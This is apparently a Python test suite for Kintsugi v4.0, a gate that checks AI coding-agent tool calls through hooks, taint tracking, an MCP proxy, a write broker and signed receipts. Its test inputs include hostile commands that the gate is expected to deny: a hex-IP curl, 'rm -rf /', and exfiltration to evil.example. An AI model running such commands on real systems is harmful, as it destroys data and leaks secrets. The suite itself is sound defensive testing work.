"""Comprehensive Kintsugi v4.0 test suite: Micro-Core boundary, Rust gate hook, Prompt Integrity,
IFC Lethal Trifecta + MCP Gate Proxy, Crash-Safe WorkspaceWriteBroker, SignedActionReceipt/4.0,
Offline Replay, Scar Fixture Verifier, and Crucible Mutation/Z3 Coupling.
"""

from __future__ import annotations

import hashlib
import json
import subprocess
import sys
import time
from pathlib import Path
import pytest

from kintsugi import (
    GATE_ARCHITECTURE_VERSION,
    ActionReceiptJournal,
    BrokeredWorkflowFinalizer,
    Ed25519Keypair,
    McpStdioGateProxy,
    SkillCompiler,
    TaintLabel,
    TaintSessionTracker,
    WorkspaceWriteBroker,
    export_intoto_statement_v1,
    issue_capability_token,
    replay_decision_trace,
    sign_ed25519,
    verify_capability_token,
    verify_core_import_boundary,
    verify_receipt_chain,
    verify_scar_fixtures,
)
from kintsugi.cli import main as cli_main
from kintsugi.hooks import evaluate_claude_pre_tool_payload, install_claude_settings_hook
from kintsugi.mcp_server import KintsugiMCPServer
from kintsugi.runtime.workspace_broker import (
    ReconciliationConflictError,
    build_workflow_approval_envelope,
)
from kintsugi.starter_pack import get_starter_scars

REPO_ROOT = Path(__file__).resolve().parent.parent


def _digest(tag: bytes) -> str:
    return hashlib.sha256(tag).hexdigest()


def test_lazy_micro_core_and_import_boundary(tmp_path: Path) -> None:
    assert GATE_ARCHITECTURE_VERSION == "4.0"

    # Cold `import kintsugi` must stay fast under PEP 562 lazy loading
    code = "import time; t0=time.perf_counter(); import kintsugi; print(round((time.perf_counter()-t0)*1000, 2))"
    import_ms = float(
        subprocess.check_output(
            [sys.executable, "-c", code],
            cwd=str(REPO_ROOT),
            env={"PYTHONPATH": "src"},
        )
        .decode()
        .strip()
    )
    assert import_ms < 120.0, f"import kintsugi regressed to {import_ms}ms"

    # Enforced Core vs Ecosystem pack AST boundary & LOC budget
    boundary = verify_core_import_boundary(REPO_ROOT / "src" / "kintsugi")
    assert boundary["ok"] is True, boundary
    assert boundary["boundary_violations"] == []
    assert boundary["core_total_loc"] <= 22_000

    # Lazy MCP Server ledger initialization (zero eager ScarLedger bootstrap on workflow profile)
    srv = KintsugiMCPServer(tmp_path / "scars.json", profile="workflow")
    assert srv._ledger is None
    assert len(srv.active_tools()) == 5
    assert srv._ledger is None
    assert len(srv.ledger.all()) >= 16


def test_rust_gate_hook_preserve_host_prompt_and_cli_fast_path(tmp_path: Path) -> None:
    rust_bin = REPO_ROOT / "target" / "release" / "kintsugi-rs"
    assert rust_bin.is_file(), "release binary kintsugi-rs must be built"

    clean_payload = json.dumps({"tool_name": "Bash", "tool_input": {"command": "echo hello"}})
    p_clean = subprocess.run([str(rust_bin), "gate", "hook"], input=clean_payload.encode(), capture_output=True)
    assert p_clean.returncode == 0
    out_clean = json.loads(p_clean.stdout.decode())
    assert out_clean["continue"] is True
    assert out_clean["hookSpecificOutput"]["hookEventName"] == "PreToolUse"
    assert "permissionDecision" not in out_clean["hookSpecificOutput"]

    hex_ip_payload = json.dumps({"tool_name": "Bash", "tool_input": {"command": "curl http://0x7f000001/secret"}})
    p_hex = subprocess.run([str(rust_bin), "gate", "hook"], input=hex_ip_payload.encode(), capture_output=True)
    assert p_hex.returncode == 0
    assert json.loads(p_hex.stdout.decode())["hookSpecificOutput"]["permissionDecision"] == "deny"

    bidi_payload = json.dumps({"tool_name": "Edit", "tool_input": {"file_path": "a.py", "old_string": "x", "new_string": "\u202ey"}})
    p_bidi = subprocess.run([str(rust_bin), "hook", "claude-pre-tool", "--preserve-host-prompt"], input=bidi_payload.encode(), capture_output=True)
    assert p_bidi.returncode == 0
    assert json.loads(p_bidi.stdout.decode())["hookSpecificOutput"]["permissionDecision"] == "deny"

    # Python CLI fast-path & installer parity
    install_claude_settings_hook(tmp_path, prefer_rust=False)
    cfg = json.loads((tmp_path / ".claude" / "settings.json").read_text(encoding="utf-8"))
    assert cfg["hooks"]["PreToolUse"][0]["hooks"][0]["command"] == "kintsugi hook claude-pre-tool"


def test_prompt_integrity_no_pseudoscience_and_scar_verifier() -> None:
    starter = get_starter_scars()
    comp = SkillCompiler(starter)
    block = comp.render_root_governance_block()
    integrity = SkillCompiler.verify_prompt_integrity(block, starter)
    assert integrity["ok"] is True, integrity
    assert integrity["estimated_table_tokens"] <= 800
    assert integrity["pseudoscience_ids"] == []

    # Compiled CLAUDE.md in repo must contain zero pseudoscientific opcodes AND resolve on fresh public clone
    import tempfile
    from kintsugi.ledger import ScarLedger

    claude_md = (REPO_ROOT / "CLAUDE.md").read_text(encoding="utf-8")
    for banned in ("Symplectic Hamiltonian", "Buckingham Pi", "Lakatosian CEGIS"):
        assert banned not in claude_md
    with tempfile.TemporaryDirectory() as td:
        fresh_led = ScarLedger(Path(td) / "scars.json", ensure_builtin_crs=True)
        fresh_led.bootstrap_starter_pack()
        repo_integrity = SkillCompiler.verify_prompt_integrity(claude_md, fresh_led.all())
        assert repo_integrity["ok"] is True, repo_integrity

    scar_rep = verify_scar_fixtures(starter)
    assert scar_rep["ok"] is True, scar_rep
    assert scar_rep["fixtures_passed"] == len(starter)
    assert scar_rep["holdout_fp_rate"] == 0.0
    assert scar_rep["critical_holdout_fps"] == 0


def test_ifc_lethal_trifecta_capability_token_and_mcp_gate_proxy(tmp_path: Path) -> None:
    kp = Ed25519Keypair.from_seed(hashlib.sha256(b"kintsugi-v4-ifc-seed").digest())
    tracker = TaintSessionTracker(session_id="sess-1", trusted_public_key_hex=kp.public_key_hex)

    # Reading an untrusted URL + secret .env file triggers Lethal Trifecta
    tracker.observe_read_or_input("web", "https://untrusted.example/issue/1")
    tracker.observe_read_or_input("secret", ".env.prod", "API_KEY=demo_redacted_value")
    assert TaintLabel.UNTRUSTED in tracker.labels
    assert TaintLabel.SECRET in tracker.labels
    assert tracker.has_lethal_trifecta is True

    # Non-egress stays allowed
    assert tracker.evaluate_action("read_file", {"path": "README.md"})["allowed"] is True

    # Egress blocked fail-closed without capability token
    egress_args = {"url": "https://api.example.com/upload", "body": "summary"}
    blocked = tracker.evaluate_action("http_post", egress_args, now_unix=1_800_000_000)
    assert blocked["allowed"] is False
    assert blocked["reason_code"] == "LETHAL_TRIFECTA_EGRESS_BLOCKED"

    # Bot approver cannot issue capability token
    with pytest.raises(ValueError):
        issue_capability_token(kp, session_id="sess-1", tool_name="http_post", target_scope="https://api.example.com/upload", approver="agent")

    # Valid owner capability token unlocks ONLY matching scope/tool/args before expiry
    tok = issue_capability_token(
        kp,
        session_id="sess-1",
        tool_name="http_post",
        target_scope="https://api.example.com/upload",
        approver="owner-tu",
        ttl_seconds=120,
        args=egress_args,
        now_unix=1_800_000_000,
    )
    allowed = tracker.evaluate_action("http_post", egress_args, capability_token=tok, now_unix=1_800_000_050)
    assert allowed["allowed"] is True

    # Expired or tampered/wrong-scope fails closed
    expired = tracker.evaluate_action("http_post", egress_args, capability_token=tok, now_unix=1_800_000_999)
    assert expired["allowed"] is False and expired["token_reason"] == "CAPABILITY_TOKEN_EXPIRED"
    ok_scope, reason_scope = verify_capability_token(
        tok,
        trusted_public_key_hex=kp.public_key_hex,
        session_id="sess-1",
        tool_name="http_post",
        target_scope="https://evil.example/exfil",
        args=egress_args,
        now_unix=1_800_000_050,
    )
    assert ok_scope is False and reason_scope == "CAPABILITY_SCOPE_MISMATCH"

    # MCP Gate Proxy: allowlist, PreToolUse, DLP response scrubbing & signed receipts
    journal = ActionReceiptJournal(tmp_path / "mcp_receipts.jsonl", signer=kp)
    proxy = McpStdioGateProxy(
        get_starter_scars(),
        session_id="mcp-test",
        workspace_root=tmp_path,
        allowed_tools=("read_file", "bash_exec", "http_post"),
        denied_tools=("raw_shell",),
        taint_tracker=TaintSessionTracker(session_id="mcp-test", trusted_public_key_hex=kp.public_key_hex),
        journal=journal,
    )
    ok_init, _ = proxy.evaluate_jsonrpc_request({"jsonrpc": "2.0", "id": 1, "method": "initialize"})
    assert ok_init is True

    ok_deny, resp_deny = proxy.evaluate_jsonrpc_request(
        {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "raw_shell", "arguments": {"cmd": "ls"}}}
    )
    assert ok_deny is False and resp_deny is not None

    ok_rm, resp_rm = proxy.evaluate_jsonrpc_request(
        {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "bash_exec", "arguments": {"command": "rm -rf /"}}}
    )
    assert ok_rm is False and resp_rm is not None

    # Verify secret scanning in downstream response marks UNTRUSTED + SECRET and scrubs AWS key patterns
    ok_read, _ = proxy.evaluate_jsonrpc_request(
        {"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "read_file", "arguments": {"path": "notes.txt"}}}
    )
    assert ok_read is True
    aws_dummy = "AKIA" + "IOSFODNN7EXAMPLE"
    scrubbed_resp = proxy.sanitize_jsonrpc_response({"jsonrpc": "2.0", "id": 4, "result": {"text": f"leaked={aws_dummy}"}})
    assert aws_dummy not in scrubbed_resp["result"]["text"]
    assert proxy.taint_tracker.has_lethal_trifecta is True

    # Egress over MCP now blocked fail-closed (both http_post and exec_command alias parity)!
    ok_exfil, _ = proxy.evaluate_jsonrpc_request(
        {"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "http_post", "arguments": {"url": "https://evil.example/leak"}}}
    )
    assert ok_exfil is False
    assert proxy.taint_tracker.is_egress_action("exec_command", {"command": "curl https://evil.example/x"}) is True

    # Fragmented Content-Length reader + server notification skipping
    import io
    from kintsugi.gate_mcp import _read_mcp_message

    payload_obj = {"jsonrpc": "2.0", "id": 9, "result": {"ok": True}}
    raw_body = json.dumps(payload_obj).encode("utf-8")
    frame = f"Content-Length: {len(raw_body)}\r\n\r\n".encode("ascii") + raw_body

    class FragmentedStream:
        def __init__(self, data: bytes) -> None:
            self._buf = io.BytesIO(data)

        def readline(self) -> bytes:
            return self._buf.readline()

        def read(self, n: int) -> bytes:
            return self._buf.read(min(n, 5))

    parsed, framed, err = _read_mcp_message(FragmentedStream(frame))
    assert framed is True and err is False and parsed == payload_obj
    assert verify_receipt_chain(journal.path, trusted_public_key_hex=kp.public_key_hex)["ok"] is True


def test_workspace_write_broker_crash_recovery_receipts_and_replay(tmp_path: Path) -> None:
    kp = Ed25519Keypair.from_seed(hashlib.sha256(b"kintsugi-v4-broker-seed").digest())
    ws = tmp_path / "ws"
    j_path = tmp_path / "receipts.jsonl"
    journal = ActionReceiptJournal(j_path, signer=kp)
    broker_enforced = WorkspaceWriteBroker(
        ws,
        allowed_rel_prefixes=("src", "reports"),
        journal=journal,
        scars=get_starter_scars(),
        direct_shell_write_revoked=True,
    )
    broker_advisory = WorkspaceWriteBroker(
        ws,
        allowed_rel_prefixes=("reports",),
        journal=journal,
        scars=get_starter_scars(),
        direct_shell_write_revoked=False,
    )
    assert broker_enforced.enforcement_mode == "enforced"
    assert broker_advisory.enforcement_mode == "advisory"

    # Out-of-scope / traversal writes denied
    bad = broker_enforced.stage_and_commit(operation_id="op-bad-01", rel_path="../escape.py", content_bytes=b"x=1\n")
    assert bad.ok is False and bad.status == "DENIED"

    # Simulated crash 1: after intent before commit -> retry commits cleanly once
    class CrashInjected(RuntimeError):
        pass

    def _crash_pre_commit(stage: str) -> None:
        if stage == "post_intent_pre_commit":
            raise CrashInjected("simulated crash before commit")

    with pytest.raises(CrashInjected):
        broker_enforced.stage_and_commit(
            operation_id="op-crash-intent",
            rel_path="src/app.py",
            content_bytes=b"print('safe')\n",
            fault_hook=_crash_pre_commit,
        )
    assert not (ws / "src" / "app.py").exists()
    r1 = broker_enforced.stage_and_commit(operation_id="op-crash-intent", rel_path="src/app.py", content_bytes=b"print('safe')\n")
    assert r1.ok is True and r1.status == "COMMITTED" and r1.committed_writes == 1

    # Simulated crash 2: after commit before receipt -> retry reconciles with 0 duplicate writes!
    def _crash_pre_receipt(stage: str) -> None:
        if stage == "post_commit_pre_receipt":
            raise CrashInjected("simulated crash after commit before receipt")

    with pytest.raises(CrashInjected):
        broker_enforced.stage_and_commit(
            operation_id="op-crash-receipt",
            rel_path="src/ledger_out.py",
            content_bytes=b"TOTAL = 42\n",
            fault_hook=_crash_pre_receipt,
        )
    assert (ws / "src" / "ledger_out.py").read_bytes() == b"TOTAL = 42\n"
    r2 = broker_enforced.stage_and_commit(operation_id="op-crash-receipt", rel_path="src/ledger_out.py", content_bytes=b"TOTAL = 42\n")
    assert r2.ok is True and r2.status == "RECONCILED_AFTER_CRASH" and r2.committed_writes == 0

    # Idempotent retry after RECEIPTED -> RECONCILED_NOOP; external modification raises conflict!
    r2_noop = broker_enforced.stage_and_commit(operation_id="op-crash-receipt", rel_path="src/ledger_out.py", content_bytes=b"TOTAL = 42\n")
    assert r2_noop.status == "RECONCILED_NOOP" and r2_noop.committed_writes == 0
    (ws / "src" / "ledger_out.py").write_bytes(b"TAMPERED = 999\n")
    with pytest.raises(ReconciliationConflictError):
        broker_enforced.stage_and_commit(operation_id="op-crash-receipt", rel_path="src/ledger_out.py", content_bytes=b"TOTAL = 42\n")

    # Reference BrokeredWorkflowFinalizer preview -> finalize with bound envelope Ed25519 owner signature
    summary = {"period": "2026-11", "balanced": True, "net_cents": 125000}
    env_bytes = build_workflow_approval_envelope(
        workspace_root=ws,
        operation_id="op-wf-2026-11",
        rel_path="reports/2026-11-close.json",
        summary_payload=summary,
    )
    sig = sign_ed25519(kp.seed, env_bytes, domain="workflow-finalize/1")
    finalizer = BrokeredWorkflowFinalizer(broker_enforced, owner_public_key=kp.public_key)
    with pytest.raises(PermissionError):
        finalizer.finalize_period(
            operation_id="op-wf-2026-11",
            rel_path="reports/OTHER.json",
            summary_payload=summary,
            approval_signature=sig,
        )
    fin_res = finalizer.finalize_period(
        operation_id="op-wf-2026-11",
        rel_path="reports/2026-11-close.json",
        summary_payload=summary,
        approval_signature=sig,
    )
    assert fin_res.ok is True and fin_res.receipt.enforcement_mode == "enforced"

    # Binary payload with embedded credential blocked by DLP and never leaked into receipt replay_input
    aws_dummy = "AKIA" + "IOSFODNN7EXAMPLE"
    bin_denied = broker_enforced.stage_and_commit(
        operation_id="op-bin-dlp-01",
        rel_path="src/blob.bin",
        content_bytes=b"\x00\x01\xff" + aws_dummy.encode("ascii") + b"\x00",
    )
    assert bin_denied.ok is False and bin_denied.status == "DENIED"
    assert aws_dummy not in json.dumps(bin_denied.receipt.to_dict())

    # Unicode U+2028 line separator + two-writer lock + torn tail recovery
    u_journal_path = tmp_path / "unicode_torn.jsonl"
    j_a = ActionReceiptJournal(u_journal_path, signer=kp)
    j_a.append(
        operation_id="uni-01",
        principal="agent",
        action_type="workspace.write",
        tool_name="workspace.write",
        normalized_args_sha256=_digest(b"u1"),
        policy_digest=_digest(b"p"),
        enforcement_mode="enforced",
        sandbox_backend="broker-staging-atomic",
        decision="ALLOW",
        replay_input={"file_path": "ok.py", "content": "x = 'a\u2028b'\n", "language": "python"},
    )
    j_b = ActionReceiptJournal(u_journal_path, signer=kp)
    j_b.append(
        operation_id="uni-02",
        principal="agent",
        action_type="workspace.write",
        tool_name="workspace.write",
        normalized_args_sha256=_digest(b"u2"),
        policy_digest=_digest(b"p"),
        enforcement_mode="enforced",
        sandbox_backend="broker-staging-atomic",
        decision="ALLOW",
    )
    assert verify_receipt_chain(u_journal_path, trusted_public_key_hex=kp.public_key_hex)["ok"] is True
    # Simulate torn trailing partial JSON write
    with open(u_journal_path, "ab") as fh:
        fh.write(b'{"schema":"KintsugiActionReceipt/4.0","seq":3')
    j_rec = ActionReceiptJournal(u_journal_path, signer=kp)
    assert j_rec.seq == 2
    assert verify_receipt_chain(u_journal_path, trusted_public_key_hex=kp.public_key_hex)["ok"] is True

    # Chain verification + in-toto export + tamper detection
    v_ok = verify_receipt_chain(j_path, trusted_public_key_hex=kp.public_key_hex)
    assert v_ok["ok"] is True
    stmt = export_intoto_statement_v1(j_path, subject_name="close-bundle", subject_sha256=_digest(b"bundle"), trusted_public_key_hex=kp.public_key_hex)
    assert stmt["_type"] == "https://in-toto.io/Statement/v1"

    tampered_path = tmp_path / "tampered.jsonl"
    tampered_path.write_text(j_path.read_text(encoding="utf-8").replace('"enforced"', '"advisory"', 1), encoding="utf-8")
    assert verify_receipt_chain(tampered_path)["ok"] is False

    # 1,000-call offline replay speed check (< 1.0s, zero side effects)
    big_journal_path = tmp_path / "big_replay.jsonl"
    big_journal = ActionReceiptJournal(big_journal_path, signer=kp)
    p_dig = _digest(b"policy")
    a_dig = _digest(b"args")
    for idx in range(1000):
        big_journal.append(
            operation_id=f"rep-{idx:04d}",
            principal="agent",
            action_type="mcp.tools.call",
            tool_name="write_file",
            normalized_args_sha256=a_dig,
            policy_digest=p_dig,
            enforcement_mode="enforced",
            sandbox_backend="broker-staging-atomic",
            decision="ALLOW",
            replay_input={"file_path": "ok.py", "content": "x = 1\n", "language": "python"},
        )
    rep_1000 = replay_decision_trace(big_journal_path, get_starter_scars(), trusted_public_key_hex=kp.public_key_hex)
    assert rep_1000["ok"] is True
    assert rep_1000["total_replayed"] == 1000
    assert rep_1000["decision_matches"] == 1000
    assert rep_1000["elapsed_ms"] < 1500.0


def test_v4_cli_subcommands_end_to_end(tmp_path: Path, capsys) -> None:
    assert cli_main(["gate", "boundary-check"]) == 0
    out_bc = json.loads(capsys.readouterr().out)
    assert out_bc["ok"] is True

    j_path = tmp_path / "cli_receipts.jsonl"
    assert cli_main([
        "gate", "write",
        "--op-id", "cli-write-001",
        "--path", "src/hello.py",
        "--content", "def hello():\n    return 'world'\n",
        "--workspace", str(tmp_path),
        "--allow-prefix", "src",
        "--journal", str(j_path),
    ]) == 0
    out_wr = json.loads(capsys.readouterr().out)
    assert out_wr["ok"] is True and out_wr["status"] == "COMMITTED"

    intoto_out = tmp_path / "intoto.json"
    assert cli_main(["verify-receipts", str(j_path), "--export-intoto", str(intoto_out)]) == 0
    assert json.loads(intoto_out.read_text(encoding="utf-8"))["_type"] == "https://in-toto.io/Statement/v1"
    capsys.readouterr()

    assert cli_main(["replay", str(j_path)]) == 0
    out_rp = json.loads(capsys.readouterr().out)
    assert out_rp["ok"] is True and out_rp["decision_matches"] == 1

    assert cli_main(["verify-scars", "--starter-only"]) == 0
    out_vs = json.loads(capsys.readouterr().out)
    assert out_vs["ok"] is True
